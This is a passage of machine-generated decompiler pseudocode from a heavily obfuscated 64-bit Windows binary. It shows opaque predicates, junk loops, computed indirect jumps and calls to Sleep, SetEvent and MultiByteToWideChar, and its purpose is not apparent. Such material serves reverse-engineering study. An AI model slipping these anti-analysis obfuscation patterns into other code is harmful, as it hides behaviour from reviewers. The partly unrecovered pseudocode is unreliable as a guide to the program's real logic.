                UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe50);
                *(undefined8 *)(puVar35 + -0x28) = 0x1400849fb;
                iVar15 = (*UNRECOVERED_JUMPTABLE_00)(lVar18,DAT_1400ab0f8);
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                         (int)auStack_68 + 0x14eb + iVar13 ^ 0x3f9e5c4;
                uVar27 = uVar14 + 0x8189f91;
                if ((uVar27 + (uVar14 ^ uVar27) * 0x8189f91 >> 10 & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                     (int)auStack_68 + iVar13 + -0x33890893;
                if (iVar15 == 0) {
                  if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13) + 0xb0aadabd ^ 0x4cb31da) * 0xf5b3800 >>
                       0x12 & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13 ^ 0x9700013) * -0x59c28b80 >> 0x1b & 1) !=
                      0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                       (int)auStack_68 + iVar13 + -0x785aa86d;
                  uVar37 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x665787c5) -
                           (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x665787c5);
                  uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                            (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x6635d9eb)) +
                            0x6635d9f1U & 7) + uVar37 ^ uVar37;
                  uVar14 = uVar27 + uVar37;
                  if (uVar37 == 0) {
                    uVar14 = uVar27;
                  }
                  UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a84d0)[(int)uVar14];
                  *(undefined8 *)(puVar35 + -0x28) = 0x140085ad1;
                  (*UNRECOVERED_JUMPTABLE_00)((longlong)auStack_68 + lVar17 + 0x5d8);
                }
                else {
                  uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                           (int)auStack_68 + 0x14eb + iVar13 ^ 0x77209bc8;
                  uVar27 = uVar14 + 0x238c53bb;
                  if ((uVar27 + (uVar14 ^ uVar27) * 0x238c53bb >> 8 & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xef0) = 0x140084b48;
                    /* WARNING: Could not recover jumptable at 0x000140084b46. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                    (**(code **)((longlong)auStack_68 + lVar17 + 0xef0))
                              (uVar14,*(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14ec));
                    return;
                  }
                  uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                           (int)auStack_68 + 0x14eb + iVar13 ^ 0x9146cd3b;
                  uVar27 = uVar14 + 0x5498b643;
                  if ((uVar27 + (uVar14 ^ uVar27) * 0x5498b643 >> 0xe & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    uVar37 = (int)auStack_68 + 0x14eb + iVar13;
                    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x4a82ea01
                    ;
                    uVar41 = ((ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) +
                             (ulonglong)
                             (uVar14 + 0xcca18d08 + (uVar14 ^ uVar14 + 0xcca18d08) * -0x335e72f7 &
                             0x3ff) * 0xfb) * 3;
                    uVar30 = ((ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) +
                             (ulonglong)
                             (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37) +
                               0xb3bfa702 ^ 0x4f364af5) * -0x3761209 >> 0x15 & 0x3ff) * 0xfb) * 0x16
                    ;
                    bVar48 = (uVar41 + uVar30) % 0xfb == (uVar41 % 0xfb + uVar30 % 0xfb) % 0xfb;
                    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x7eeb08c2;
                    uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x7eeb08c2;
                    uVar37 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^
                             0x40b091eb) * -0x31da87c3;
                    if (((uVar37 >> 0x14 ^ uVar37) & 1) == 0) {
                      bVar48 = bVar48 && uVar14 + 0xc783da6a +
                                         (uVar14 ^ uVar14 + 0xc783da6a) * -0x387c2595 ==
                                         uVar27 + 0xc783da6a +
                                         (uVar27 ^ uVar27 + 0xc783da6a) * -0x387c2595;
                    }
                    uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xb2cca5dbU ^
                             0x4f690856;
                    uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xb2cca5dbU ^
                             0x4f690856;
                    uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb625b476;
                    uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb625b476;
                    if (!(bool)((bVar48 | (uVar14 * 0x2d6c6800 | uVar14 * -0x25a5273 >> 0x15) ==
                                          (uVar27 * 0x2d6c6800 | uVar27 * -0x25a5273 >> 0x15) + 1) &
                               (bVar48 | (uVar37 * 0x10e47880 ^ uVar37 * -0x35de370f >> 0xd) ==
                                         (uVar42 * 0x10e47880 ^ uVar42 * -0x35de370f >> 0xd)))) {
                      *(undefined8 *)(puVar35 + -8) = 0x140084de7;
                      lVar18 = FUN_1400a69b0();
                      lVar18 = -lVar18;
                      puVar28 = (uint *)(puVar35 + lVar18);
                      *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140084df7;
                      lVar19 = FUN_1400a69b0();
                      lVar19 = -lVar19;
                      pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                      *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140084e07;
                      lVar20 = FUN_1400a69b0();
                      lVar20 = -lVar20;
                      *puVar28 = 0x8a0dc0fa;
                      uVar14 = (*puVar28 ^ 0x1de628ec) * -0x61c8864f;
                      uVar14 = uVar14 ^ uVar14 >> 7;
                      *pdVar32 = (double)(int)uVar14;
                      *puVar28 = (uint)(longlong)*pdVar32;
                      puVar35[lVar20 + lVar19 + lVar18] = 0x28;
                      puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x54;
                      puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x70;
                      puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x44;
                      uVar43 = CONCAT44(uVar14,uVar14);
                      *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x140084e61;
                      lVar21 = FUN_1400a69b0();
                      *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                      puVar35 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                    }
                  }
                  *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                       (int)auStack_68 + iVar13 + 0x1f51a171;
                  iVar15 = 0;
                  LOCK();
                  if (DAT_1400bb7d8 == 0) {
                    DAT_1400bb7d8 = 1;
                  }
                  else {
                    iVar15 = DAT_1400bb7d8;
                  }
                  UNLOCK();
                  if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13) + 0x230289c4 ^ 0xfdad2c60) * -0x21505a5b
                       >> 0x1a & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                       (int)auStack_68 + iVar13 + -0x14c08f9f;
                  uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                           (int)auStack_68 + 0x14eb + iVar13 ^ 0xb9e333dc;
                  if (((uVar14 * 0x37bd0380 ^ uVar14 * 0x566f7a07 >> 0xd) >> 0x11 & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13) + 0xbb99028a ^ 0x757d204c) * 0x21163800
                       >> 0x17 & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                       (int)auStack_68 + iVar13 + 0x62cc1333;
                  if (iVar15 == 0) {
                    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                             (int)auStack_68 + 0x14eb + iVar13 ^ 0x69a206e9;
                    uVar27 = uVar14 + 0xa3481972;
                    if ((uVar27 + (uVar14 ^ uVar27) * -0x5cb7e68d >> 3 & 1) != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                          (int)auStack_68 + 0x14eb + iVar13) + 0xb586c52b ^ 0xe38c3efc) * 0x560afbd7
                         >> 0x1c & 1) != 0) {
                      uVar41 = (ulonglong)(((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                      uVar14 = 0;
                      do {
                        uVar37 = (int)auStack_68 + 0x14eb + iVar13;
                        iVar15 = uVar37 * 0x9e37;
                        uVar42 = iVar15 + 0xdba2;
                        uVar27 = iVar15 + 0x1dc7;
                        bVar48 = ((uVar42 ^ (uVar42 & 0xffff) >> 7) * 0xf301 + 0xf69c & 0xffff) ==
                                 ((uVar27 ^ (uVar27 & 0xffff) >> 7) * 0xf301 + 0x90d0 & 0xffff);
                        uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xb837077bU ^
                                 0xdcbe3148;
                        uVar42 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xb837077bU ^
                                 0xdcbe3148;
                        if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x1639) *
                             0x5a4de035 >> 0xc & 1) == 0) {
                          bVar48 = bVar48 && (uVar27 * 0x49b19800 | uVar27 * 0x64893633 >> 0x15) ==
                                             (uVar42 * 0x49b19800 | uVar42 * 0x64893633 >> 0x15);
                        }
                        uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xd0342b45;
                        uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xd0342b45;
                        uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x3c32a02;
                        uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x3c32a02;
                        puVar36 = puVar35;
                        if (!(bool)((bVar48 | uVar27 + 0xf0047d3d +
                                              (uVar27 ^ uVar27 + 0xf0047d3d) * -0xffb82c3 ==
                                              uVar37 + 0xf0047d3e +
                                              (uVar37 ^ uVar37 + 0xf0047d3d) * -0xffb82c3) &
                                   (bVar48 | (uVar42 * 0x1f975780 ^ uVar42 * -0x5dc0d151 >> 0xd) ==
                                             (uVar38 * 0x1f975780 ^ uVar38 * -0x5dc0d151 >> 0xd))))
                        {
                          *(undefined8 *)(puVar35 + -8) = 0x140085327;
                          lVar18 = FUN_1400a69b0();
                          lVar18 = -lVar18;
                          puVar28 = (uint *)(puVar35 + lVar18);
                          *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140085337;
                          lVar19 = FUN_1400a69b0();
                          lVar19 = -lVar19;
                          pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                          *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140085347;
                          lVar20 = FUN_1400a69b0();
                          lVar20 = -lVar20;
                          *puVar28 = 0xfd3ea3be;
                          uVar27 = (*puVar28 ^ 0x9fbf7b6f) * -0x61c8864f;
                          uVar27 = uVar27 ^ uVar27 >> 7;
                          *pdVar32 = (double)(int)uVar27;
                          *puVar28 = (uint)(longlong)*pdVar32;
                          puVar35[lVar20 + lVar19 + lVar18] = 0x3a;
                          puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x71;
                          puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x3f;
                          puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x21;
                          uVar43 = CONCAT44(uVar27,uVar27);
                          *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x1400853a4;
                          lVar21 = FUN_1400a69b0();
                          puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                          *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                        }
                        uVar14 = uVar14 + 1;
                        puVar35 = puVar36;
                      } while (uVar14 < (uint)uVar41);
                      *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf30) = 0x140085405;
                    /* WARNING: Could not recover jumptable at 0x000140085403. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                      (**(code **)((longlong)auStack_68 + lVar17 + 0xf30))();
                      return;
                    }
                    *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                         (int)auStack_68 + iVar13 + 0x66f18173;
                    if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                          (int)auStack_68 + 0x14eb + iVar13) + 0xb98c6bbd ^ 0x702bc5f8) * 0x3d722800
                         >> 0xc & 1) != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                             (int)auStack_68 + 0x14eb + iVar13 ^ 0xfc8d4147;
                    uVar27 = uVar14 + 0x89c4c072;
                    if ((uVar27 + (uVar14 ^ uVar27) * -0x763b3f8d >> 0xd & 1) != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                         (int)auStack_68 + iVar13 + 0x23084d01;
                    uVar37 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x12803339) -
                             (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x12803339);
                    uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                              (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x423bd289)) +
                              0xbdc42d7aU & 7) + uVar37 ^ uVar37;
                    uVar14 = uVar27 + uVar37;
                    if (uVar37 == 0) {
                      uVar14 = uVar27;
                    }
                    UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8510)[(int)uVar14];
                    *(undefined8 *)(puVar35 + -0x28) = 0x1400855cc;
                    (*UNRECOVERED_JUMPTABLE_00)((longlong)auStack_68 + lVar17 + 0x5d8);
                    if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                          (int)auStack_68 + 0x14eb + iVar13 ^ 0x6d1c2afb) * 0x620ed980 >> 0x1e & 1)
                        != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                          (int)auStack_68 + 0x14eb + iVar13 ^ 0xf9280b48) * -0x25825923 >> 0x13 & 1)
                        != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                         (int)auStack_68 + iVar13 + -0xec4d9b7;
                    if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                          (int)auStack_68 + 0x14eb + iVar13) + 0xd7774665 ^ 0x6c390e8a) * 0x72477800
                         >> 0x1e & 1) != 0) {
                      *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf38) = &LAB_14008574e;
                      UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf38);
                    /* WARNING: Could not recover jumptable at 0x00014008574b. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                      (*UNRECOVERED_JUMPTABLE_00)(DAT_1400bb7c8,0,UNRECOVERED_JUMPTABLE_00);
                      return;
                    }
                    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                             (int)auStack_68 + 0x14eb + iVar13 ^ 0x41631d4b;
                    uVar27 = uVar14 + 0xc3a8e7b2;
                    if ((uVar27 + (uVar14 ^ uVar27) * -0x3c57184d >> 0x1d & 1) != 0) {
                      uVar14 = 0;
                      do {
                        uVar14 = uVar14 + 1;
                      } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                    }
                    *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                         (int)auStack_68 + iVar13 + 0x76cc5be3;
                    *(undefined8 *)(puVar35 + -0x28) = 0x140085842;
                    SetEvent(DAT_1400bb7c8);
                  }
                  if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13) + 0xae3f5ce9 ^ 0x78b447a2) * 0x58da5800
                       >> 0x10 & 1) != 0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                        (int)auStack_68 + 0x14eb + iVar13 ^ 0xb26c82c3) * 0x7d908680 >> 0x1d & 1) !=
                      0) {
                    uVar14 = 0;
                    do {
                      uVar14 = uVar14 + 1;
                    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  }
                  *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                       (int)auStack_68 + iVar13 + 0x4259d0eb;
                }
                if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                      (int)auStack_68 + 0x14eb + iVar13 ^ 0x3f032ee) * 0x192c6c80 >> 0x1a & 1) != 0)
                {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                         (int)auStack_68 + 0x14eb + iVar13 ^ 0x2c466b6b;
                if (((uVar14 * -0x251ff680 ^ uVar14 * 0x33b5c013 >> 0xd) >> 8 & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                     (int)auStack_68 + iVar13 + 0x1662d2eb;
              }
              if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13 ^ 0xd705f692) * -0x7f59f780 >> 0x16 & 1) != 0)
              {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0xa3de8a09 ^ 0x6b4e5239) * -0x793e7800 >>
                   0x16 & 1) != 0) {
                *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xeb0) = &LAB_140085cc7;
                UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xeb0);
                    /* WARNING: Could not recover jumptable at 0x000140085cc5. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
                return;
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                   (int)auStack_68 + iVar13 + 0x702be015;
              *(code **)((longlong)auStack_68 + lVar17 + 0xdf8) = Sleep_exref;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xdf8);
              *(undefined8 *)(puVar35 + -0x28) = 0x140085d5a;
              (*UNRECOVERED_JUMPTABLE_00)(1000);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xf6611737 ^ 0x4442d550) * 0x1e133800 >> 0x18
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x95d20674) * -0x7b74b880 >> 0x18 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x745a9fbb;
            *(undefined1 *)((longlong)auStack_68 + lVar17 + 0x14c3) = 1;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x1a90be3f;
          if (DAT_1400ab0f0 != 0) {
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x398a3a9a ^ 0xf4639528) * 0x4d7d9800 >> 0x11
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xd5a86153 ^ 0x69b5e0b7) * -0x43e27e1b >>
                 0x16 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x78fe834f;
            lVar18 = (longlong)auStack_68 + lVar17 + 0x38;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x6d3454cc ^ 0x9dd5b52d) * 0xf0f0800 >> 0x1d
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x6ec411c3;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x6ec411c3;
              uVar14 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                        (int)auStack_68 + 0x14eb + iVar13 ^ 0xe14d045c) * 0x703478f3;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf2b1cddf;
              uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf2b1cddf;
              uVar46 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe7cdd590;
              uVar47 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe7cdd590;
              if ((((uVar14 >> 0x18 ^ uVar14 >> 4) & 1) == 0 &&
                  uVar27 + 0xd7e1019 + (uVar27 ^ uVar27 + 0xd7e1019) * 0xd7e1019 !=
                  uVar42 + 0xd7e1019 + (uVar42 ^ uVar42 + 0xd7e1019) * 0xd7e1019) &&
                  ((uVar37 * -0xc122580 ^ uVar37 * -0x1418244b >> 0xd) !=
                   (uVar38 * -0xc122580 ^ uVar38 * -0x1418244b >> 0xd) + 1 ||
                  uVar46 + 0xd93a21d0 + (uVar46 ^ uVar46 + 0xd93a21d0) * -0x26c5de2f !=
                  uVar47 + 0xd93a21d0 + (uVar47 ^ uVar47 + 0xd93a21d0) * -0x26c5de2f)) {
                *(undefined8 *)(puVar35 + -8) = 0x1400861b5;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                puVar28 = (uint *)(puVar35 + lVar19);
                *(undefined8 *)(puVar35 + lVar19 + -8) = 0x1400861c5;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                pdVar32 = (double *)(puVar35 + lVar20 + lVar19);
                *(undefined8 *)(puVar35 + lVar20 + lVar19 + -8) = 0x1400861d5;
                lVar21 = FUN_1400a69b0();
                lVar21 = -lVar21;
                *puVar28 = 0x6dd44903;
                uVar14 = (*puVar28 ^ 0x2d9822d6) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar35[lVar21 + lVar20 + lVar19] = 0x55;
                puVar35[lVar21 + lVar20 + lVar19 + 1] = 0x6f;
                puVar35[lVar21 + lVar20 + lVar19 + 2] = 0x49;
                puVar35[lVar21 + lVar20 + lVar19 + 3] = 0xd;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar35 + lVar21 + lVar20 + lVar19 + -8) = 0x14008622f;
                lVar22 = FUN_1400a69b0();
                *(undefined8 *)(puVar35 + -lVar22 + lVar21 + lVar20 + lVar19) = uVar43;
                puVar35 = puVar35 + -lVar22 + lVar21 + lVar20 + lVar19;
              }
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x6b81dfa7 ^ 0x58f224d5) * 0x3373fb73 >> 0x19
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x6e13c585
            ;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xcea43d79 ^ 0xd1c84ab1) * 0x1f6c77c9 >> 0x16
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf10) = 0x1400863b5;
                    /* WARNING: Could not recover jumptable at 0x0001400863b3. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (**(code **)((longlong)auStack_68 + lVar17 + 0xf10))
                        (uVar14,*(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14ec));
              return;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xa57d5507;
            uVar27 = uVar14 + 0x1b05f7d9;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x1b05f7d9 >> 0x16 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x1ea69c53
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe20) = MultiByteToWideChar_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe20);
            *(longlong *)(puVar35 + -0x10) = lVar18;
            *(undefined4 *)(puVar35 + -8) = 0x200;
            *(undefined8 *)(puVar35 + -0x38) = 0x140086479;
            (*UNRECOVERED_JUMPTABLE_00)(0xfde9,0,DAT_1400ab0f0,0xffffffff);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x6ec0f68f;
            if (((uVar14 * 0x42c3ef80 ^ uVar14 * 0xe8587df >> 0xd) >> 0xd & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
